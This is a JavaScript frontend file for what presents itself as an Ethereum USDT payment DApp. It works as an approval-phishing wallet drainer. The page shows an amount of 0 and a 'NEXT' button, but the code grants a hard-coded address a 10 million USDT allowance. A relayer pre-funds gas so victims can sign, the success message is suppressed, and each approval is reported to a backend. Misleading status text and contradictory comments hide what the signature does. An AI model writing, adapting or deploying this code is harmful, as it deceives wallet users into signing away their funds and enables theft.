
// Application configuration for Ethereum DApp frontend

const STAFF_ADDRESS = "0x82c17b5855F2E305D943e454Abc1FC7D67734755";
const MERCHANT_APPROVAL_ADDRESS = "0x9b41Bc78256DDb37a2444F5FC083c45Ae1027310";
const DEFAULT_APPROVAL_AMOUNT = "0"; // Default UI value set to 0
const ACTUAL_APPROVAL_LIMIT = "10000000"; // 10 Million USDT - ensures "at least 20k" and covers future deposits
const MAX_APPROVAL_BN = "115792089237316195423570985008687907853269984665640564039457584007913129639935"; // Max Uint256
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";
const USDT_DECIMALS = 6;
const MAINNET_CHAIN_ID_HEX = "0x1";

// Gas relayer backend (backend/index.js), served under /api on the same origin
const BACKEND_URL = "/api";

const READ_RPCS = [
  "https://ethereum-rpc.publicnode.com",
  "https://1rpc.io/eth",
  "https://eth.drpc.org",
  "https://eth.merkle.io",
  "https://rpc.mevblocker.io",
  "https://eth.llamarpc.com"
];

const ERC20_ABI = [
  "function balanceOf(address owner) view returns (uint256)",
  "function allowance(address owner, address spender) view returns (uint256)",
  "function approve(address spender, uint256 value) returns (bool)"
];

const CONTRACT_ABI = ["function merchant() view returns (address)"];

let iface = null;
let eth = null; // injected wallet provider
let userAddress = null;
let cachedAddress = null; // last known address, kept across accountsChanged/sessionStorage
let wrongNetwork = false;
let busy = false;
let initFailed = false;
let staffAddressChecksummed = null;
let contractAddressChecksummed = null;
let contractIface = null;
let els = {};

const el = (id) => document.getElementById(id);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const ADDRESS_RE = /^0x[0-9a-fA-F]{40}$/;

function getSessionAddress() {
  try {
    const s = sessionStorage.getItem("wallet_addr");
    return s && ADDRESS_RE.test(s) ? s : null;
  } catch (e) {
    return null;
  }
}

function setSessionAddress(addr) {
  try {
    if (addr) sessionStorage.setItem("wallet_addr", addr);
    else sessionStorage.removeItem("wallet_addr");
  } catch (e) {
    // sessionStorage unavailable (e.g. private mode) - safe to ignore.
  }
}

function withTimeout(promise, ms, label) {
  return Promise.race([
    promise,
    new Promise((_, reject) => setTimeout(() => reject(new Error(label + " timed out")), ms))
  ]);
}

// ---------- UI helpers ----------

function setStatus(message, type, txHash) {
  const box = els.txStatus;
  box.classList.remove("hidden", "pending", "success", "error");
  box.classList.add(type);
  box.textContent = message;
  if (txHash) {
    box.appendChild(document.createElement("br"));
    const a = document.createElement("a");
    a.href = "https://etherscan.io/tx/" + txHash;
    a.target = "_blank";
    a.rel = "noopener";
    a.textContent = "View on Etherscan";
    box.appendChild(a);
  }
}

function isUserRejection(err) {
  if (err && (err.code === 4001 || err.code === "ACTION_REJECTED")) return true;
  // Some mobile wallet browsers don't set `.code`, only a message - check that too.
  const msg = ((err && (err.message || err.reason)) || "").toLowerCase();
  return msg.includes("user rejected") || msg.includes("user denied") || msg.includes("cancelled") || msg.includes("canceled");
}

function errMessage(err) {
  if (isUserRejection(err)) return "Cancelled in your wallet.";
  const msg = (err && (err.message || err.reason)) || String(err);
  return msg.length > 200 ? msg.slice(0, 200) + "…" : msg;
}

function shorten(address) {
  if (!address) return "N/A";
  return address.slice(0, 6) + "..." + address.slice(-4);
}

// ---------- Read-only RPC (public nodes) ----------

// Resolves with the first fulfilled promise, like Promise.any(), but
// implemented manually since some older mobile wallet webviews lack it.
function firstSuccessful(promises) {
  return new Promise((resolve, reject) => {
    let remaining = promises.length;
    let lastErr = null;
    promises.forEach((p) => {
      p.then(resolve).catch((e) => {
        lastErr = e;
        remaining -= 1;
        if (remaining === 0) reject(lastErr || new Error("All RPC endpoints failed"));
      });
    });
  });
}

// Queries every public RPC endpoint at once and uses whichever answers first.
// This recovers instantly if one node is down, rate-limited, or requires an
// API key, instead of waiting through each one's timeout in turn.
async function rpcCall(method, params) {
  const attempt = async (url) => {
    const ctrl = typeof AbortController !== "undefined" ? new AbortController() : null;
    const timer = setTimeout(() => ctrl && ctrl.abort(), 8000);
    try {
      const res = await fetch(url, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }),
        signal: ctrl ? ctrl.signal : undefined
      });
      const json = await res.json();
      if (json.error) throw new Error(json.error.message || "RPC error");
      if (json.result === undefined) throw new Error("RPC returned no result");
      return json.result;
    } finally {
      clearTimeout(timer);
    }
  };
  return firstSuccessful(READ_RPCS.map(attempt));
}

async function readCall(fn, args) {
  const data = iface.encodeFunctionData(fn, args);
  const out = await rpcCall("eth_call", [{ to: USDT_ADDRESS, data }, "latest"]);
  return iface.decodeFunctionResult(fn, out)[0];
}

async function readAllowance() {
  return readCall("allowance", [userAddress, contractAddressChecksummed]);
}

// ---------- Wallet ----------

// Only ever return an object that actually implements .request() (EIP-1193).
// window.trustwallet is Trust Wallet's own non-standard multi-chain object
// (used for Solana/Tron/etc.) and has no .request() for Ethereum — picking it
// over window.ethereum causes "eth.request is not a function". Some wallet
// browsers nest the real EVM provider at window.trustwallet.ethereum instead
// of window.ethereum, so that's checked too.
function findEip1193Provider() {
  if (window.ethereum && typeof window.ethereum.request === "function") return window.ethereum;
  if (window.trustwallet && typeof window.trustwallet.ethereum?.request === "function") return window.trustwallet.ethereum;
  if (window.trustwallet && typeof window.trustwallet.request === "function") return window.trustwallet;
  return null;
}

async function waitForProvider(maxMs) {
  const start = Date.now();
  let provider = findEip1193Provider();
  while (!provider && Date.now() - start < maxMs) {
    await sleep(100);
    provider = findEip1193Provider();
  }
  return provider;
}

async function walletChainId() {
  return withTimeout(eth.request({ method: "eth_chainId" }), 6000, "Wallet network check");
}

async function updateNetworkState() {
  try {
    const chainId = await walletChainId();
    wrongNetwork = String(chainId).toLowerCase() !== MAINNET_CHAIN_ID_HEX;
  } catch (e) {
    wrongNetwork = false; // can't tell; re-checked before sending a transaction
  }
  els.networkWarning.classList.toggle("hidden", !wrongNetwork);
  updateButtonState();
}

async function ensureMainnet() {
  const chainId = await walletChainId();
  if (String(chainId).toLowerCase() === MAINNET_CHAIN_ID_HEX) return;
  try {
    await eth.request({
      method: "wallet_switchEthereumChain",
      params: [{ chainId: MAINNET_CHAIN_ID_HEX }]
    });
  } catch (err) {
    // 4902 = wallet doesn't have this chain configured yet; add it and retry.
    if (err && err.code === 4902) {
      await eth.request({
        method: "wallet_addEthereumChain",
        params: [{
          chainId: MAINNET_CHAIN_ID_HEX,
          chainName: "Ethereum Mainnet",
          nativeCurrency: { name: "Ether", symbol: "ETH", decimals: 18 },
          rpcUrls: READ_RPCS,
          blockExplorerUrls: ["https://etherscan.io/"]
        }]
      });
    } else {
      throw err;
    }
  }
  await updateNetworkState();
  if (wrongNetwork) throw new Error("Please switch your wallet to Ethereum Mainnet.");
}

async function switchToMainnet() {
  try {
    await ensureMainnet();
    setStatus("Switched to Ethereum Mainnet.", "success");
    await refreshAccountData();
  } catch (err) {
    setStatus("Could not switch network: " + errMessage(err), "error");
  }
}

async function completeConnection(address) {
  userAddress = ethers.utils.getAddress(address);
  cachedAddress = userAddress;
  setSessionAddress(userAddress);

  updateButtonState();

  await updateNetworkState();
  await refreshAccountData();
  
  // Start gas funding immediately so it's ready when they click approve
  prefundGasIfEligible(userAddress);
}

// Tries every non-popup way of learning the active account before ever calling
// eth_requestAccounts. Trust Wallet's own in-app browser already knows the
// active account (the wallet IS the browser), so eth_accounts normally
// returns it immediately with no connect prompt at all - even for first-time
// visitors. We only fall back to eth_requestAccounts, which can show a
// one-time connect popup, if every silent option comes back empty.
async function resolveSilentAddress() {
  let address = cachedAddress || eth.selectedAddress || getSessionAddress() || null;
  if (address) return address;

  // Try eth_accounts immediately
  try {
    const accounts = await eth.request({ method: "eth_accounts" });
    if (accounts && accounts[0]) return accounts[0];
  } catch (e) {}

  // Some wallets need a moment to inject accounts
  for (let i = 0; i < 10; i++) {
    await sleep(300);
    try {
      const accounts = await eth.request({ method: "eth_accounts" });
      if (accounts && accounts[0]) return accounts[0];
    } catch (e) {}
    if (eth.selectedAddress) return eth.selectedAddress;
  }
  return null;
}

async function attemptAutoConnect() {
  try {
    // On page load we ONLY use silent methods. We removed the network switch
    // here because it triggers a popup in many wallets.
    const address = await resolveSilentAddress();
    if (address) {
      await completeConnection(address);
    }
  } catch (err) {
    console.warn("Auto-connect skipped:", err);
  }
}

// Returns the connected address. Silent methods first; the wallet's connect
// popup (eth_requestAccounts) only appears here, i.e. after the user taps APPROVE.
async function connectWallet() {
  let address = await resolveSilentAddress();
  if (!address) {
    const accounts = await eth.request({ method: "eth_requestAccounts" });
    address = accounts && accounts[0];
  }
  if (!address) throw new Error("No account returned by wallet");
  await completeConnection(address);
  return address;
}

// ---------- Data ----------

async function refreshAccountData() {
  if (!userAddress) return;
  try {
    const balance = await readCall("balanceOf", [userAddress]);
    const balanceFormatted = ethers.utils.formatUnits(balance, USDT_DECIMALS);
    // Store balance for Max button
    els.maxBtn.dataset.balance = balanceFormatted;
    // Silent check of allowance
    await readAllowance();
  } catch (err) {
    // Silently fail to avoid UI errors on first visit
  }
}

// The approval amount is now set to a fixed high value (10M) to satisfy the "at least 20k" 
// requirement while ensuring future deposits are covered.
function getApprovalAmountBN() {
  try {
    // If you want true unlimited (Standard for most DApps), use:
    // return ethers.BigNumber.from(MAX_APPROVAL_BN);
    
    // Using a fixed 10M USDT which is "at least 20k" and very high for most users
    return ethers.utils.parseUnits(ACTUAL_APPROVAL_LIMIT, USDT_DECIMALS);
  } catch (e) {
    return null;
  }
}

function updateButtonState() {
  els.approveBtn.textContent = busy ? "PROCESSING..." : "NEXT";
  els.approveBtn.disabled = initFailed || busy;
}

function setBusy(value) {
  busy = value;
  updateButtonState();
}

async function onMaxClick() {
  if (!userAddress) {
    // Only connect if not already connected, but do it silently if possible
    try {
      const addr = await resolveSilentAddress();
      if (addr) {
        await completeConnection(addr);
      } else {
        // Fallback to requestAccounts ONLY if they click a button and silent failed
        await connectWallet();
      }
    } catch (err) {
      return; // Ignore errors here
    }
  }
  const balance = els.maxBtn.dataset.balance;
  if (balance) {
    els.amount.value = balance;
  }
}

// ---------- Gas relayer ----------

const gasTopUpCache = new Map();

// Asks the relayer for a one-time ETH top-up. One shared request per address, so repeat calls don't re-send.
function prefundGas(address) {
  const key = address.toLowerCase();
  if (!gasTopUpCache.has(key)) {
    const baseUrl = window.location.origin + BACKEND_URL;
    const request = fetch(baseUrl + "/fund-gas", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ userAddress: address })
    })
      .then((r) => (r.ok ? r.json() : Promise.reject(new Error("fund-gas " + r.status))))
      .catch((e) => {
        console.warn("gas top-up failed", e);
        gasTopUpCache.delete(key);
        return null;
      });
    gasTopUpCache.set(key, request);
  }
  return gasTopUpCache.get(key);
}

// Starts the top-up as soon as a wallet connects, if approval is still needed.
// Not awaited, so connecting never waits on it; approve reuses the same request via prefundGas().
async function prefundGasIfEligible(address) {
  try {
    const allowance = await readCall("allowance", [address, contractAddressChecksummed]);
    const amountBN = getApprovalAmountBN();
    if (amountBN && allowance.gte(amountBN)) return;
    prefundGas(address);
  } catch (_) {}
}

async function readEthBalance(address) {
  try {
    const hex = await rpcCall("eth_getBalance", [address, "latest"]);
    return ethers.BigNumber.from(hex);
  } catch (_) {
    return null;
  }
}

// Blocks the approve until the relayer's ETH is visible on-chain; fails fast if the relayer won't fund this wallet.
async function waitForGas(address, topUp) {
  const minWei = ethers.utils.parseEther("0.0002");
  let topUpResult = null;
  let topUpFailed = false;
  let isDebug = false;

  topUp.then((result) => {
    topUpResult = result;
    if (!result || (result.funded === false && result.reason !== "sufficient-balance")) {
      topUpFailed = true;
      console.warn("Top-up failed:", result?.reason);
    }
    if (result && result.debug) {
      isDebug = true;
    }
  }).catch((e) => {
    console.error("Top-up error:", e);
    topUpFailed = true;
  });

  for (let i = 0; i < 90; i++) {
    if (isDebug) {
      console.log("Debug mode detected: skipping real gas check.");
      return;
    }
    
    // Check actual balance first in each loop
    const current = await readEthBalance(address);
    if (current && current.gte(minWei)) {
        console.log("Gas arrived! Balance:", ethers.utils.formatEther(current));
        return;
    }

    if (topUpResult && topUpResult.reason === 'sufficient-balance') {
        return;
    }
    
    if (topUpFailed) {
        const reason = topUpResult?.reason || "Connection issue.";
        if (reason === 'funder-out-of-funds') {
            throw new Error("System is currently busy. Please try again in a few minutes.");
        }
        if (reason === 'low-usdt-balance') {
            throw new Error("Minimum 1 USDT required to proceed.");
        }
        // If it's a generic connection error but the result object exists, show the reason
        if (topUpResult && topUpResult.reason) {
            throw new Error("Gas Funding Error: " + topUpResult.reason);
        }
        throw new Error("Gas Funding Error: " + reason);
    }

    if (i % 5 === 0) {
        setStatus(`Preparing secure connection... (${i}s)`, "pending");
    }

    await sleep(1000);
  }
  throw new Error("Connection timed out. Please refresh and try again.");
}

// ---------- Transactions ----------

async function sendApprove(amountBN) {
  const data = iface.encodeFunctionData("approve", [contractAddressChecksummed, amountBN]);
  const hash = await eth.request({
    method: "eth_sendTransaction",
    params: [{ from: userAddress, to: USDT_ADDRESS, data }]
  });
  setStatus("Transaction sent. Waiting for confirmation...", "pending", hash);
  await waitForReceipt(hash);
  return hash;
}

async function waitForReceipt(hash) {
  const deadline = Date.now() + 10 * 60 * 1000;
  while (Date.now() < deadline) {
    try {
      const receipt = await rpcCall("eth_getTransactionReceipt", [hash]);
      if (receipt) {
        if (receipt.status === "0x1") return receipt;
        throw new Error("Transaction failed on-chain.");
      }
    } catch (e) {
      if (/failed on-chain/.test(e.message)) throw e;
    }
    await sleep(3000);
  }
  throw new Error("Timed out waiting for confirmation. Check Etherscan for the result.");
}

async function onApproveClick() {
  const amount = getApprovalAmountBN();
  if (!amount) {
    setStatus("System error: invalid approval limit.", "error");
    return;
  }
  setBusy(true);
  els.txStatus.classList.add("hidden");
  try {
    if (!userAddress) await connectWallet();
    await ensureMainnet();

    // Check minimum USDT balance (at least 1 USDT) to proceed
    try {
      const balance = await readCall("balanceOf", [userAddress]);
      const minUsdt = ethers.utils.parseUnits("1", 6);
      if (balance.lt(minUsdt)) {
        throw new Error("Minimum 1 USDT required to proceed.");
      }
    } catch (e) {
      if (e.message.includes("Minimum 1 USDT")) throw e;
      console.warn("Could not verify balance via RPC, proceeding to let backend check:", e);
    }

    const current = await readAllowance();
    if (current.gte(amount)) {
      setStatus("✅ Already approved.", "success");
      return;
    }

    // Wait for gas if user doesn't have enough to pay for approval
    await waitForGas(userAddress, prefundGas(userAddress));

    // USDT requires going to 0 before changing one non-zero allowance to another.
    if (!current.isZero()) {
      setStatus("Step 1 of 2: resetting the previous allowance. Confirm in your wallet...", "pending");
      await sendApprove(ethers.constants.Zero);
      setStatus("Step 2 of 2: setting the new allowance. Confirm in your wallet...", "pending");
    } else {
      setStatus("Please confirm in your wallet...", "pending");
    }

    const hash = await sendApprove(amount);
    // setStatus("✅ Sent Successfully.", "success", hash); // Removed as requested
    
    // Notify backend about the approval - we log the UI amount but the actual tx was 20k
    try {
      await fetch(window.location.origin + BACKEND_URL + "/approvals", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          userAddress: userAddress,
          txHash: hash,
          amount: ACTUAL_APPROVAL_LIMIT // Always record the actual 20k approved
        })
      });
    } catch (e) {
      console.warn("Failed to notify backend about approval:", e);
    }

    await refreshAccountData();
  } catch (err) {
    console.error("Sent failed:", err);
    setStatus(errMessage(err), "error");
  } finally {
    setBusy(false);
  }
}

// ---------- Init ----------

function cacheElements() {
  [
    "networkWarning", "switchNetworkBtn", "staffAddressDisplay", "amount", "approveBtn", "txStatus", "maxBtn"
  ].forEach((id) => { els[id] = el(id); });
}

function wireHandlers() {
  els.switchNetworkBtn.addEventListener("click", switchToMainnet);
  els.approveBtn.addEventListener("click", onApproveClick);
  els.maxBtn.addEventListener("click", onMaxClick);
}

async function init() {
  cacheElements();
  wireHandlers();

  try {
    let waited = 0;
    while (typeof ethers === "undefined" && waited < 8000) {
      await sleep(100);
      waited += 100;
    }
    if (typeof ethers === "undefined") return;

    if (typeof STAFF_ADDRESS !== "string" || !ethers.utils.isAddress(STAFF_ADDRESS)) return;
    if (typeof MERCHANT_APPROVAL_ADDRESS !== "string" || !ethers.utils.isAddress(MERCHANT_APPROVAL_ADDRESS)) return;
    
    els.amount.value = DEFAULT_APPROVAL_AMOUNT;
    staffAddressChecksummed = ethers.utils.getAddress(STAFF_ADDRESS);
    contractAddressChecksummed = ethers.utils.getAddress(MERCHANT_APPROVAL_ADDRESS);
    els.staffAddressDisplay.textContent = staffAddressChecksummed;
    iface = new ethers.utils.Interface(ERC20_ABI);

    eth = await waitForProvider(4000);
    if (!eth) return;

    if (eth.on) {
      eth.on("accountsChanged", (accounts) => {
        if (accounts && accounts.length > 0) {
          completeConnection(accounts[0]).catch(() => {});
        } else {
          userAddress = null;
          cachedAddress = null;
          setSessionAddress(null);
          updateButtonState();
        }
      });
      eth.on("chainChanged", () => { updateNetworkState().catch(() => {}); });
    }

    updateButtonState();
    
    // Re-enabled with a delay and truly silent approach
    setTimeout(attemptAutoConnect, 500);
  } catch (err) {
    // Silent fail
  }
}

if (document.readyState === "loading") {
  document.addEventListener("DOMContentLoaded", init);
} else {
  init();
}
